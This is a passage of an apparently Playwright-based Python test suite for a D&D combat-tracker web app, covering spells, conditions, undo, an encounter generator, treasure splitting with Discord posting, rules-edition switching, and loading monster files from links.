    eq(a.e("exReads({t:'a',n:'Hold Person (1/Day)',d:'The goblin casts Hold Person (spell save DC 13).'})"),
       "Casts Hold Person (DC 13) · 1/Day", "single spell with its own DC")
    check("no DC" in a.e("exReads({t:'a',n:'Hold Person',d:'The goblin casts Hold Person.'})"), "single spell without any DC says how to add one")
    a.e(f"findC({g}).x=[{{t:'a',n:'Spellcasting',d:{json.dumps(sc)}}},{{t:'a',n:'Hold Person (1/Day)',d:'The goblin casts Hold Person.'}}]")
    eq(a.e(f"exReads(findC({g}).x[1],findC({g}))"), "Casts Hold Person (DC 12 from its Spellcasting entry) · 1/Day", "DC taken from the creature's Spellcasting entry")
    # own DC is used when cast in combat
    a.e(f"findC({g}).x=[{{t:'a',n:'Hold Person (1/Day)',d:'The goblin casts Hold Person (spell save DC 13).'}}]")
    a.e(f"S.list.forEach(function(c){{c.init=20}});S.turnId={g};ui.cardOpen=true;renderBoard()")
    k = a.e(f"actsOf(monFor(findC({g}))).find(function(p){{return p.n==='Hold Person'}}).key")
    a.click(f'#turn [data-act="use"][data-i="{k}"]')
    eq(a.e("ui.act && ui.act.d && ui.act.d.save && ui.act.d.save.dc"), 13, "cast uses its own DC 13")
    eq(a.errors, [], "errors:")


@test
def rider_save_keeps_on_hit_conditions(b):
    """Bug A1: an attack whose hit grapples and then asks for a rider save (Grell-style): a saved target is still Grappled."""
    a = App(b)
    g = a.mon("mm-goblin-warrior")[0]; h = a.pc("Hero"); p2 = a.pc("Pal")
    txt = ("Melee Attack Roll: +4, reach 10 ft. Hit: 7 (1d10 + 2) Piercing damage. If the target is Medium or smaller, it has the "
           "Grappled condition (escape DC 12) from the tentacles. Constitution Saving Throw: DC 11. Failure: The target has the "
           "Poisoned condition and the Paralyzed condition.")
    d = a.j(f"parseAct('Test Tentacles', {json.dumps(txt)}, 'a')")
    eq((d["rider"], d["hconds"], d["esc"]), ({"ab": 2, "dc": 11}, ["Grappled"], 12), "rider save, on-hit conditions and escape DC read")
    a.e(f"findC({g}).x=[{{t:'a',n:'Test Tentacles',d:{json.dumps(txt)}}}];findC({g}).hideBase=true;S.list.forEach(function(c){{c.init=c.id==={g}?20:5}});S.turnId={g};ui.cardOpen=true;save();renderBoard()")
    a.click('#turn [data-act="use"]')
    a.e(f"ui.sel={{}};ui.sel[{h}]=true;ui.sel[{p2}]=true;ui.out[{h}]='rsave';renderPad()")
    a.click('#pad [data-act="papply"]')
    hc, pc2 = a.j(f"findC({h}).conds"), a.j(f"findC({p2}).conds")
    check("Grappled" in hc and "Poisoned" not in hc and "Paralyzed" not in hc, f"hit but saved: Grappled only: {hc}")
    check(all(x in pc2 for x in ("Grappled", "Poisoned", "Paralyzed")), f"hit and failed: all three: {pc2}")
    eq((a.e(f"findC({h}).gb"), a.e(f"findC({h}).gdc")), (g, 12), "the saved target is grappled by the attacker, escape DC 12")
    eq(a.errors, [], "errors:")


@test
def ac_reset_to_sheet(b):
    """Bug check (27 Nov): AC changed to 20 by hand could not go back to the sheet's 13. The sheet AC is now kept apart."""
    a = App(b)
    h = a.pc("Hero", ac=13)
    a.e(f"ddbSet(libOf(findC({h})),'ac',13)")  # as a D&D Beyond import does
    a.e(f"S.edit={h};S.tab='edit';ui.drawer=true;renderDrawer()")
    a.pg.fill('#drawer input[data-ed="ac"]', "20"); a.pg.dispatch_event('#drawer input[data-ed="ac"]', "change")
    eq((a.c(h)["ac"], a.e(f"libOf(findC({h})).acSrc")), (20, 13), "editing AC keeps the sheet AC")
    a.e("renderDrawer()"); a.click('#drawer [data-act="acreset"]')
    eq((a.c(h)["ac"], a.e(f"libOf(findC({h})).ac")), (13, 13), "Reset AC in the editor: combatant and library back to 13")
    check(not a.pg.query_selector('#drawer [data-act="acreset"]'), "no Reset button once AC matches the sheet")
    a.e("ui.ddbMsg='';ui.merge=[];ddbUpdate([{id:1,name:'Hero',ac:16}])")
    eq(a.e(f"libOf(findC({h})).acSrc"), 16, "a new sheet AC from D&D Beyond is kept even while the difference waits to be accepted")
    eq(a.errors, [], "errors:")


@test
def folding_data_cards(b):
    """Navigation (27 Nov): Data cards fold with sensible defaults; tapping the open tab or + Add again closes the drawer."""
    a = App(b)
    a.e("ui.dopen={}")  # the real defaults
    a.click('[data-act="openadd"]'); a.click('#drawer [data-act="tab"][data-t="enc"]')
    eq([x.get_attribute("data-k") for x in a.pg.query_selector_all("#drawer .dcard.fold.on")], ["load"], "Encounters: only Load encounters open")
    check(a.pg.query_selector('#drawer [data-act="encclr"]') and a.pg.query_selector('#drawer [data-act="reinit"]'), "Clear monsters and Reroll in Load encounters")
    check(not a.pg.query_selector('#drawer [data-act="gengo"]'), "generator folded")
    a.click('#drawer [data-act="dfold"][data-k="gen"]'); check(a.pg.query_selector('#drawer [data-act="gengo"]'), "tap the title to open it")
    a.click('#drawer [data-act="dfold"][data-k="gen"]'); check(not a.pg.query_selector('#drawer [data-act="gengo"]'), "and again to close it")
    a.mon("mm-goblin-warrior", 2); a.e("S.list.forEach(function(c){c.init=0});renderAll()")
    a.click('#drawer [data-act="reinit"]'); check(a.e("S.list.every(function(c){return c.init!==0})"), "Reroll monster initiative now")
    a.click('#drawer [data-act="tab"][data-t="enc"]'); check(not a.e("ui.drawer"), "tapping the open Encounters tab closes the drawer")
    a.click('#bar [data-act="sessopen"]')
    eq([x.get_attribute("data-k") for x in a.pg.query_selector_all("#drawer .dcard.fold.on")], ["perm", "rest", "links"], "Session: Player permissions, Rest and links open, the rest folded")
    a.click('#drawer [data-act="dsec"][data-s="sess"]'); check(not a.e("ui.drawer"), "tapping the open Session tab closes the drawer")
    a.click('#bar [data-act="sessopen"]'); a.e("document.querySelector('#bar [data-act=sessopen]').click()")  # the drawer can cover the toolbar
    check(not a.e("ui.drawer"), "Data again closes it")
    a.click('[data-act="openadd"]'); a.e("S.tab='add';renderDrawer()")
    a.e("document.querySelector('#bar [data-act=openadd],[data-act=openadd]').click()")  # the drawer can cover the toolbar
    check(not a.e("ui.drawer"), "+ Add again closes it")
    a.click('[data-act="openadd"]'); a.click('#drawer [data-act="tab"][data-t="add"]')
    check(not a.e("ui.drawer"), "tapping the open Add tab closes it too")
    check("Clear all" in a.pg.inner_text('[data-act="clear"]'), "toolbar Clear says Clear all")
    eq(a.errors, [], "errors:")


@test
def undo_ten_steps(b):
    """Undo goes back up to 10 steps (27 Nov); stepping back past a player-link change says it undid that too."""
    a = App(b, query="?net=local")
    h = a.pc("Hero", hp=30); g = a.mon("mm-goblin-warrior")[0]
    for i in range(12):
        a.e(f"snap('step {i}');findC({g}).hp={10 - (i % 5)}")
    a.e("renderAll()")
    eq(a.e("ui.undoS.length"), 10, "at most 10 steps kept")
    check("10" in a.pg.inner_text('[data-act="undo"]'), "Undo shows how many steps are left")
    for i in range(11, 1, -1):
        a.click('[data-act="undo"]')
        check(f"step {i}" in a.pg.inner_text("#toast"), f"undo {12 - i} names step {i}")
    eq(a.e("ui.undoS.length"), 0, "ten undos used every step")
    check(not a.pg.query_selector('[data-act="undo"]'), "no Undo button once the steps run out")
    eq(a.e(f"findC({g}).hp"), 10 - (1 % 5), "back to the state before step 2 (step 1 value)")
    # a player change after a step is reverted with it, and the message names it
    a.e(f"snap('damage');findC({h}).hp=20;undoNotePlayer('Hero healed 5');findC({h}).hp=25;renderAll()")
    a.click('[data-act="undo"]')
    eq(a.e(f"findC({h}).hp"), 30, "board back to before the damage")
    check("Hero healed 5" in a.pg.inner_text("#toast"), "the toast names the player change it also undid")
    eq(a.errors, [], "errors:")


@test
def encounter_generator_and_namer(b):
    """Data tab: themed random encounter inside the party's XP budget; adjective names for groups."""
    a = App(b, 1024, 768)
    for n in ("A", "B", "C", "D"):
        i = a.pc(n, ac=14, hp=20); a.e(f"libOf(findC({i})).lvl=3")
    a.click('[data-act="openadd"]'); a.e("S.tab='data';S.dsec='enc';renderDrawer()")
    check(a.pg.query_selector('#drawer [data-act="gengo"]') and a.pg.query_selector('#drawer [data-act="gen"][data-k="env"]'), "generator with options in the Data tab")
    # 4 x level 3: Low 600, Moderate 900, High 1600
    for diff, lo, hi in ((0, 300, 600), (1, 600, 900), (2, 900, 1600)):
        for env, typ in (("", ""), ("forest", ""), ("crypt", "undead"), ("underdark", ""), ("grassland", ""), ("underwater", "")):
            for _ in range(8):
                r = a.j(f"(S.gen={{diff:{diff},env:'{env}',typ:'{typ}',shape:'mix'}},genRoll())")
                check(not r.get("err"), f"{diff}/{env}/{typ}: {r.get('err')}")
                check(r["xp"] <= hi and (not r.get("fit") or r["xp"] > lo), f"XP {r['xp']} outside {lo}-{hi}")
                check(r["cnt"] <= 8 and all(a.e(f"crNum('{i['cr']}')") <= 3 + (diff == 2) for i in r["items"]), "group size and CR stay manageable")
                if typ: check(all(a.e(f"MON.find(function(m){{return m.id==='{i['id']}'}}).ctype") == typ for i in r["items"]), "creature type respected")
    fits = a.j("[genFits({name:'Wolf',ctype:'beast'},'forest'),genFits({name:'Reef Shark',ctype:'beast'},'forest'),genFits({name:'Zombie',ctype:'undead'},'crypt'),genFits({name:'X',ctype:'beast',hab:['Arctic']},'arctic'),genFits({name:'Wolf',ctype:'beast',hab:['Arctic']},'forest'),genFits({name:'Yuan-ti Infiltrator',ctype:'monstrosity'},'crypt')]")
    eq(fits, [True, False, True, True, False, False], "environment rules, and a monster's own habitat list wins when present")
    # habitat lists: "any" fits every habitat on land, an empty list is Other planes, sites keep the keyword rules, old keys still work
    fits = a.j("[genFits({name:'X',hab:['any']},'forest'),genFits({name:'X',hab:['any']},'underwater'),genFits({name:'X',hab:[]},'planar'),genFits({name:'X',hab:[]},'forest'),genFits({name:'Zombie',ctype:'undead',hab:['urban']},'crypt'),genFits({name:'X',hab:['underdark']},'cave'),genFits({name:'X',hab:['coastal']},'coast')]")
    eq(fits, [True, False, True, False, True, True, True], "habitat lists")
    a.e("S.gen={env:'cave'};genOpt()"); eq(a.e("S.gen.env"), "underdark", "a saved environment from an earlier version is renamed")
    r = a.j("(S.gen={diff:1,env:'arctic',typ:'',shape:'mix'},genRoll())")
    check(not r.get("err") and all(a.e(f"genFits(MON.find(function(m){{return m.id==='{i['id']}'}}),'arctic')") for i in r["items"]), "an arctic roll only has arctic (or any-habitat) monsters")
    a.e("S.gen={diff:1,env:'',typ:'',shape:'horde'};renderDrawer()"); a.click('#drawer [data-act="gengo"]')
    n = a.e("ui.genRes.cnt"); a.click('#drawer [data-act="genadd"]')
    eq(a.e("S.list.filter(function(c){return c.kind==='mon'}).length"), n, "Add to encounter adds the rolled monsters")
    a.click('[data-act="undo"]'); eq(a.e("S.list.filter(function(c){return c.kind==='mon'}).length"), 0, "one Undo removes them")
    a.e("S.list=S.list.filter(function(c){return c.kind==='pc'});S.namer=true;addMon('mm-ogre',1);addMon('mm-ogre',3);save();renderAll()")
    names = a.j("S.list.filter(function(c){return c.kind==='mon'}).map(function(c){return c.name})")
    check(len(set(names)) == 4 and all(x.endswith(" Ogre") and x != "Ogre" and not x[-1].isdigit() for x in names), f"adjective names, all different: {names}")
    a.e("S.namer=false;addMon('mm-goblin-warrior',2)"); check(a.e("S.list[S.list.length-1].name") == "Goblin Warrior 2", "numbers when the switch is off")
    a.e("S.list=[];renderAll();S.tab='data';S.dsec='enc';ui.genRes=genRoll();renderDrawer()"); check("Add the party first" in a.pg.inner_text("#drawer"), "clear message without a party")
    check(not a.errors, a.errors)


@test
def generator_extras_and_fled(b):
    """Lock + reroll, theme packs, twist, quirk line, no repeats, save to library, rescale, end summary, Defeat / Fled."""
    a = App(b, 1024, 768)
    ids = []
    for n in ("A", "B", "C", "D"):
        i = a.pc(n, ac=14, hp=20); a.e(f"libOf(findC({i})).lvl=3"); ids.append(i)
    a.click('[data-act="openadd"]'); a.e("S.tab='data';S.dsec='enc';renderDrawer()")
    for _ in range(10):
        r = a.j("(S.gen={diff:1,env:'',typ:'',shape:'mix',pack:'goblin',tw:true},genRoll())")
        check(not r.get("err") and all(any(k in i["name"].lower() for k in ("goblin", "bugbear", "worg", "wolf")) for i in r["items"]), f"goblin pack only: {r}")
        check(r["twist"] and len(r["twist"]) == 2, "a twist comes with the roll")
    a.e("S.gen.pack='';S.gen.shape='boss';ui.genRes=genRoll();ui.genRes.items[0].lock=true;renderDrawer()"); kept = a.e("ui.genRes.items[0].id")
    for _ in range(6):
        a.click('#drawer [data-act="gengo"]'); r = a.j("ui.genRes")
        check(r["items"][0]["id"] == kept and r["items"][0].get("lock") and r["xp"] <= r["hi"], "locked monster stays, total stays in budget")
    a.e("S.seen={};MON.forEach(function(m){if(m.ctype==='undead'&&m.id!=='mm-zombie')S.seen[m.id]=Date.now()});S.gen={diff:0,env:'',typ:'undead',shape:'horde',fresh:true,tw:false}")
    check(all(a.j("genRoll().items.map(function(i){return i.id})") == ["mm-zombie"] for _ in range(5)), "recently used monsters are skipped")
    a.e("S.gen={diff:1,env:'forest',typ:'',shape:'horde',tw:true};S.quirk=true;ui.genRes=genRoll();renderDrawer()"); n = a.e("ui.genRes.cnt"); ne = a.e("S.enc.length")
    a.click('#drawer [data-act="gensave"]'); eq(a.e("S.enc.length"), ne + 1, "saved to the encounter library")
    check(a.e("S.list.filter(function(c){return c.kind!=='pc'}).length") == 0 and a.e("S.enc[S.enc.length-1].list.length") == n + 1, "saving does not touch the tracker; twist saved with it")
    a.click('#drawer [data-act="genadd"]')
    M = a.j("S.list.filter(function(c){return c.kind==='mon'})"); check(len(M) == n and all(c.get("q", "").startswith("Morale: ") for c in M), "monsters added with a morale and quirk line")
    check(a.e("S.list.some(function(c){return c.kind==='fx'&&!c.vis&&/^Twist/.test(c.name)})"), "twist added as a hidden effect")
    check("Morale" not in a.e("JSON.stringify(tableSnap())") and "Twist" not in a.e("JSON.stringify(tableSnap())"), "quirks and twists are not sent to the table view")
    # party shrinks from 4 to 1: over budget -> rescale drops monsters
    a.e(f"S.list=S.list.filter(function(c){{return c.kind!=='pc'||c.id==={ids[0]}}});save();renderDrawer()")
    check(a.pg.query_selector('#drawer [data-act="genscale"]'), "party change offers Rescale"); a.click('#drawer [data-act="genscale"]')
    xp = a.e("S.list.filter(function(c){return c.kind==='mon'}).reduce(function(s,c){return s+CRXP[c.cr]},0)"); cnt = a.e("S.list.filter(function(c){return c.kind==='mon'}).length")
    check(cnt < n and (xp <= 225 or cnt == 1), f"rescaled down to the smaller budget: {cnt} monsters, {xp} XP")
    # Defeat / Fled
    a.e("S.list=S.list.filter(function(c){return c.kind==='pc'});S.namer=false;S.quirk=false;addMon('mm-bandit',3);S.list.forEach(function(c,i){c.init=20-i});save();renderAll()")
    m1, m2, m3 = a.j("S.list.filter(function(c){return c.kind==='mon'}).map(function(c){return c.id})")
    a.click('[data-act="next"]'); a.e(f"findC({m1}).hp=7;ui.sel={{}};ui.sel[{m1}]=true;renderBoard()"); a.pg.eval_on_selector('#pad [data-act="padfled"]', "e=>e.click()")
    check(a.c(m1)["hp"] == 0 and a.c(m1).get("fled") and "flees" in a.e("S.ann.h"), "Fled: out of the fight and announced")
    check("(fled)" in a.pg.inner_text("#tbl") and "Bandit 1" not in a.pg.inner_text("#strip"), "listed as fled, gone from the turn order")
    a.e(f"ui.sel={{}};ui.sel[{m2}]=true;renderBoard()"); a.pg.eval_on_selector('#pad [data-act="paddef"]', "e=>e.click()"); eq(a.c(m2)["hp"], 0, "Defeat: instantly at 0 HP")
    a.pg.eval_on_selector(f'#tbl [data-act="revive"][data-id="{m1}"]', "e=>e.click()"); check(a.c(m1)["hp"] == 7 and not a.c(m1).get("fled"), "a fled creature comes back with its HP")
    a.e(f"ui.sel={{}};ui.sel[{m1}]=true;renderBoard()"); a.pg.eval_on_selector('#pad [data-act="padfled"]', "e=>e.click()")
    a.pg.eval_on_selector('[data-act="endc"]', "e=>e.click()"); E = a.j("S.endSum")
    eq((E["xp"], E["n"], E["fled"], E["each"]), (50, 2, 1, 50), "end summary: fled counts for XP")
    a.e("ui.drawer=true;S.tab='data';S.dsec='sess';renderDrawer()"); check("Last combat: 50 XP" in a.pg.inner_text("#drawer"), "summary shown in the Data tab")
    check(not a.errors, a.errors)


@test
def treasure_split_and_discord(b):
    """Treasure: valuables and diamonds from coins, a fair split per player, posted to a Discord webhook (kept off other devices)."""
    a = App(b, 1024, 768, query="?net=local")
    for n in ("A", "B", "C"): a.pc(n, ac=14, hp=20)
    for v in (0, 40, 299, 300, 450, 1000, 2600):
        for _ in range(6):
            L = a.j(f"lootBuild({v},['Potion of Healing'])")
            tot = L["gp"] + sum(i["v"] for i in L["items"]); eq(tot, v, f"value kept for {v}:")
            dia = [i["v"] for i in L["items"] if i["n"] == "a diamond"]
            eq(dia, [500, 300] if v >= 1000 else [300] if v >= 300 else [], f"diamonds for {v}:")
            sh = L["split"]; eq(sum(s["gp"] for s in sh), L["gp"], "all coins handed out")
            check(sum(len(s["items"]) for s in sh) == len(L["items"]) + 1, "every item and consumable goes to someone")
    L = a.j("(S.lootConv=false,lootBuild(301,[]))"); check(not L["items"] and sorted(s["gp"] for s in L["split"]) == [100, 100, 101], "switch off: coins only, even split"); a.e("S.lootConv=true")
    posted = []
    a.ctx.route("https://discord.com/api/webhooks/**", lambda r: (posted.append(r.request.post_data_json), r.fulfill(status=204, body="")))
    a.click('[data-act="openadd"]'); a.e("S.tab='data';S.dsec='sess';renderDrawer()")
    a.pg.fill("#lootv", "450"); a.click('#drawer [data-act="lootgo"]'); check("diamond (300 GP)" in a.pg.inner_text("#drawer .lootl"), "treasure listed per player with the diamond")
    a.pg.eval_on_selector('#drawer [data-act="lootsend"]', "e=>e.click()"); a.pg.wait_for_timeout(300); eq(posted, [], "nothing is sent without a webhook link")
    a.pg.fill("#hookurl", "https://discord.com/api/webhooks/123456/abc-DEF_1"); a.pg.dispatch_event("#hookurl", "change")
    a.pg.eval_on_selector('#drawer [data-act="lootsend"]', "e=>e.click()"); a.pg.wait_for_timeout(500)
    check(len(posted) == 1 and "**A**" in posted[0]["content"] and "diamond" in posted[0]["content"] and "450 GP" in posted[0]["content"], f"posted to Discord: {posted}")
    a.e("sessStart();renderDrawer()"); a.pg.eval_on_selector('#drawer [data-act="sessdisc"]', "e=>e.click()"); a.pg.wait_for_timeout(500)
    check(len(posted) == 2 and "view=table" in posted[1]["content"] and "&k=" not in posted[1]["content"], "table link posted, never the player keys")
    check("webhooks" not in a.e("JSON.stringify(tableSnap())"), "the webhook link is not sent to other devices")
    check(not a.errors, a.errors)


@test
def data_tab_sections(b):
    # Data menu (toolbar Data, 27 Nov): Session, Sources, Backup as its tabs; Encounters is a tab of the Add menu
    a = App(b); a.pc("Aer")
    a.click('#bar [data-act="sessopen"]')
    eq(a.pg.locator('#drawer .dh button').all_inner_texts(), ["Session", "Sources", "Backup"], "Data menu tabs")
    eq(a.e("dataSec()"), "sess", "Data opens on Session")
    check(not a.pg.query_selector('#drawer [data-act="close"]'), "no Close button")
    a.click('#drawer .dh .tab.on'); a.click('#bar [data-act="openadd"]')  # on a phone the drawer covers the toolbar: close it first
    eq([t.strip() for t in a.pg.locator('#drawer .dh button').all_inner_texts()], ["Add", "Encounters", "Stat block", "Spells & Conditions"], "Add menu tabs")
    want = {"enc": (["Load encounters", "Save encounter", "Encounter generator"], ["gengo", "encsave"]),
            "sess": (["Player permissions", "Rest", "Treasure", "Table view and links", "Saving throw record", "Combat log"], ["sesstog", "rest", "lootgo", "tablewin", "sesson", "logdl"]),
            "src": (["Characters", "Your files", "Rules edition", "Loaded now"], ["kanka", "ddb", "addmonfile"]),
            "bak": (["Backup file"], ["export", "import"])}
    every = [x for v in want.values() for x in v[1]]
    for sec, (titles, acts) in want.items():
        if sec == "enc":
            a.click('#drawer [data-act="tab"][data-t="enc"]'); tab = '#drawer [data-t="enc"]'
        else:
            if a.e("ui.dmode") != "data": a.click('#drawer .dh .tab.on'); a.click('#bar [data-act="sessopen"]')
            if a.e("dataSec()") != sec: a.click(f'#drawer [data-act="dsec"][data-s="{sec}"]')
            tab = f'#drawer [data-s="{sec}"]'
        eq([t.strip(" \n\u25be\u25b8") for t in a.pg.locator('.dcard h3').all_inner_texts()], titles, f"{sec}: cards")
        shown = [x for x in every if a.pg.query_selector(f'#drawer [data-act="{x}"]')]
        eq(shown, acts, f"{sec}: only its own controls")
        check("on" in a.pg.get_attribute(tab, "class"), f"{sec}: its tab marked")
    a.pg.reload(); a.pg.wait_for_function("window.STARTED === true")
    eq(a.e("S.dsec"), "bak", "the section is remembered")
    a.e("ui.drawer=false;S.dsec='bak';renderAll();openData('sess')")
    check(a.pg.is_visible('#drawer [data-act="sesson"]'), "openData jumps to a section (used by the remote-session toolbar button)")
    a.e("S.endSum={xp:50,each:50,pn:1,n:1,fled:0};renderDrawer()")
    eq(a.pg.locator('.dcard h3').first.inner_text().strip(" \n\u25be\u25b8"), "Last combat", "the last combat card leads the Session section when there is one")
    check(not a.errors, a.errors)


@test
def rules_edition_switch(b):
    # 2014 / 2024: player spells and Paladin / Ranger slots follow the character's edition; monsters stay 2024
    a = App(b)
    a.e("refLoad()"); a.pg.wait_for_function("window.__e('REF && REF.by14 && REF.spells.length') > 0")
    check(a.e("Object.keys(REF.by14).length") > 300, "SRD 5.1 spells loaded")
    sd = lambda n, ed, extra="": a.j(f"spellData('{n}',{{ed:'{ed}',dc:13,sat:5{extra}}})")
    new, old = sd("Chill Touch", "2024"), sd("Chill Touch", "2014")
    eq([new["dmg"][0]["dice"], new["atk"]["type"], new["ed"]], ["1d10", "melee spell", "2024"], "Chill Touch 2024")
    eq([old["dmg"][0]["dice"], old["atk"]["type"], old["ed"]], ["1d8", "ranged spell", "2014"], "Chill Touch 2014")
    eq(sd("Fire Bolt", "2014", ",clv:5")["dmg"][0]["dice"], "2d10", "2014 cantrip scaling wording")
    mm = sd("Magic Missile", "2014"); eq([mm["cnt"], mm["dmg"][0]["dice"], mm["dmg"][0]["type"]], [3, "1d4 + 1", "force"], "2014 Magic Missile: three darts, dice from the text")
    eq(a.j("spellData('Scorching Ray',{ed:'2014',sat:5},3)")["cnt"], 4, "2014 upcast wording: one more ray per slot level")
    eq(sd("Eldritch Blast", "2014", ",clv:5")["cnt"], 2, "2014 Eldritch Blast beams by level")
    fb = sd("Fireball", "2014"); eq([fb["kind"], fb["succ"], fb["save"]["dc"]], ["save", "half", 13], "2014 Fireball")
    eq(sd("Shining Smite", "2014")["ed"], "2024", "a spell that is not in SRD 5.1 keeps its 2024 version")
    eq(sd("Chill Touch", "2024")["dmg"][0]["dice"], "1d10", "the 2024 lookup is unchanged afterwards")
    # default, per-character override, slots
    w = a.pc("Pal", abil={"cha": 16})
    a.e("var l=S.lib[S.lib.length-1];l.parsed=[{class:'paladin',subclass:'',level:1}];l.spells=['Chill Touch','Bless'];save()")
    eq(a.j("[pcEd(S.lib[S.lib.length-1]),pcSlots(S.lib[S.lib.length-1]).slots]"), ["2024", [2]], "default 2024: a level 1 Paladin has slots")
    a.click('[data-act="openadd"]'); a.e("S.tab='data';S.dsec='src';renderDrawer()")
    a.click('#drawer [data-act="set"][data-k="pcEd"][data-v="2014"]')
    eq(a.j("[S.pcEd,pcEd(S.lib[S.lib.length-1]),pcSlots(S.lib[S.lib.length-1]).slots]"), ["2014", "2014", []], "2014: no Paladin slots at level 1")
    eq(a.j("(function(){var l={ed:'2014',parsed:[{class:'paladin',level:3},{class:'sorcerer',level:1}]},m={ed:'2024',parsed:l.parsed};return [pcSlots(l).slots,pcSlots(m).slots];})()"),
       [[3], [4, 2]], "multiclass half-casters round down in 2014, up in 2024")
    a.e(f"ui.drawer=false;S.turnId={w};ui.cardOpen=true;ui.pcSpOpen=true;renderAll()")
    check("2014 rules" in a.pg.inner_text('#turn .pcsp summary'), "turn card says which rules the spells use")
    a.click('#turn [data-act=pcast][data-s="Chill Touch"]')
    eq(a.e("ui.act.d.dmg[0].dice"), "1d8", "the player casts the 2014 version")
    a.click('#pad [data-act=actx]')
    a.e(f"S.edit={w};S.tab='edit';ui.drawer=true;renderDrawer()")
    a.pg.select_option('#drawer [data-pe="ed"]', "2024")
    eq(a.j("[S.lib[S.lib.length-1].ed,pcEd(S.lib[S.lib.length-1])]"), ["2024", "2024"], "one character can differ from the default")
    a.pg.reload(); a.pg.wait_for_function("window.STARTED === true")
    eq(a.j("[S.pcEd,S.lib[S.lib.length-1].ed]"), ["2014", "2024"], "both settings are saved")
    # Spells & Conditions: both versions of a spell, starting on the default
    a.e("refLoad()"); a.pg.wait_for_function("window.__e('REF && REF.by14 && REF.spells.length') > 0")
    a.e("ui.drawer=true;S.tab='ref';ui.ref='Chill Touch';renderDrawer()")
    t = a.pg.inner_text('#drawer'); check("1d8" in t and "SRD 5.1" in t, "2014 text shown first when the default is 2014")
    a.click('#drawer [data-act="refed"][data-v="2024"]')
    t = a.pg.inner_text('#drawer'); check("1d10" in t and "SRD 5.1" not in t, "switch to the 2024 text")
    a.e("ui.ref='Feeblemind';renderDrawer()"); check("no 2024 version" in a.pg.inner_text('#drawer'), "a 2014-only spell is in the reference")
    a.e("ui.ref='Shining Smite';renderDrawer()"); check(not a.pg.query_selector('#drawer [data-act="refed"]'), "no switch for a spell with one version")
    check(not a.errors, a.errors)


@test
def startup_problems_are_reported(b):
    # a part of the program that does not arrive, or fails while loading, gives a message instead of a blank page
    for body, want in ((None, "Could not load js/board.js"), ("throw new Error('boom');", "The app could not start")):
        ctx = b.new_context(); pg = ctx.new_page()
        def broken(route, body=body):
            route.abort() if body is None else route.fulfill(body=body, content_type="text/javascript")
        ctx.route("**/js/board.js", lambda route: broken(route))
        pg.goto(URL); pg.wait_for_selector("body > p", timeout=8000)
        check(want in pg.inner_text("body > p"), f"message for a broken part: {pg.inner_text('body > p')}")
        ctx.close()


@test
def your_file_by_link(b):
    # Your files can also come from a link: read once, stored like a picked file, Update reads it again.
    # Made-up data, served by the test instead of a real host. Google Drive links go through its API with a key.
    body = {"monsters": [{"name": "Test Lurker", "id": "t-lurker", "ac": 13, "hp": 22, "abil": [10, 12, 14, 8, 10, 6]}],
            "spells": [{"n": "Test Spark", "tx": "A made-up spell."}]}
    seen = []

    def serve(route):
        u = route.request.url
        seen.append(u)
        if "fields=name" in u:
            return route.fulfill(status=200, content_type="application/json", headers={"access-control-allow-origin": "*"}, body='{"name":"drive-book.json"}')
        if "denied" in u:
            return route.fulfill(status=403, headers={"access-control-allow-origin": "*"}, body="no")
        if "BADKEY" in u:
            return route.fulfill(status=400, content_type="application/json", headers={"access-control-allow-origin": "*"},
                                 body='{"error":{"code":400,"message":"API key not valid. Please pass a valid API key."}}')
        route.fulfill(status=200, content_type="application/json", headers={"access-control-allow-origin": "*"}, body=json.dumps(body))

    def open_src(a):
        a.click('[data-act="openadd"]'); a.e("S.tab='data';S.dsec='src';renderDrawer()")

    a = App(b)
    for pat in ("https://gist.githubusercontent.com/**", "https://www.googleapis.com/**", "https://dl.dropboxusercontent.com/**"):
        a.ctx.route(pat, serve)
    n = a.e("MON.length"); open_src(a)
    a.pg.fill("#monurl", "not a link"); a.click('[data-act="addmonlink"]')
    check("not a link" in a.pg.inner_text("#drawer") and a.e("CUSTOM.length") == 0, "a non-link is refused")
    a.pg.fill("#monurl", "https://drive.google.com/file/d/1AbCdEfGhIjKlMnOp/view?usp=sharing"); a.click('[data-act="addmonlink"]')
    check("needs a Google API key" in a.pg.inner_text("#drawer"), "a Drive link without a key says what is missing")
    a.pg.fill("#monurl", "https://files.example/my/book.json"); a.click('[data-act="addmonlink"]')
    check("only read from Dropbox" in a.pg.inner_text("#drawer") and a.e("CUSTOM.length") == 0, "a host outside the security policy is refused with the reason")
    a.pg.fill("#monurl", "https://gist.githubusercontent.com/denied/book.json"); a.click('[data-act="addmonlink"]')
    a.pg.wait_for_function("window.__e('String(FNOTE && FNOTE.t)').indexOf('Could not read') === 0")
    a.errors.clear()                                       # the 403 above is the point of that step
    eq(a.e("CUSTOM.length"), 0, "a refused link changes nothing")
    a.pg.fill("#monurl", "https://drive.google.com/file/d/1AbCdEfGhIjKlMnOp/view?usp=sharing"); a.pg.fill("#mongkey", "BADKEY")
    a.click('[data-act="addmonlink"]')
    a.pg.wait_for_function("window.__e('String(FNOTE && FNOTE.t)').indexOf('400') > 0")
    note = a.e("FNOTE.t")
    check("not valid" in note and "Google says" in note and "API key not valid" in note, "a bad key is named, with Google's own words: " + note)
    a.errors.clear(); a.pg.fill("#mongkey", "")
    a.pg.fill("#monurl", "https://gist.githubusercontent.com/my/book.json")
    with a.pg.expect_navigation():
        a.click('[data-act="addmonlink"]')
    a.pg.wait_for_function("window.STARTED === true")
    eq(a.j("[MON.length,CUSTOM[0].name,CUSTOM[0].url,CUSTOM[0].monsters.length,CUSTOM[0].spells.length]"),
       [n + 1, "book.json", "https://gist.githubusercontent.com/my/book.json", 1, 1], "the linked file is stored and merged")
    body["monsters"][0]["hp"] = 30                         # the file changes at its host: Update fetches it again
    open_src(a); check("linked" in a.pg.inner_text("#drawer"), "the list marks it as linked")
    with a.pg.expect_navigation():
        a.click('[data-act="updmonlink"]')
    a.pg.wait_for_function("window.STARTED === true")
    eq(a.j("[CUSTOM.length,CUSTOM[0].monsters[0].hp,MON.find(function(m){return m.name==='Test Lurker'}).hp]"), [1, 30, 30], "Update replaces the same file")
    open_src(a)                                            # Google Drive: share link + key become an API request
    a.pg.fill("#monurl", "https://drive.google.com/file/d/1AbCdEfGhIjKlMnOp/view?usp=sharing"); a.pg.fill("#mongkey", "KEY123")
    with a.pg.expect_navigation():
        a.click('[data-act="addmonlink"]')
    a.pg.wait_for_function("window.STARTED === true")
    check("https://www.googleapis.com/drive/v3/files/1AbCdEfGhIjKlMnOp?alt=media&key=KEY123" in seen, "Drive is read through its API")
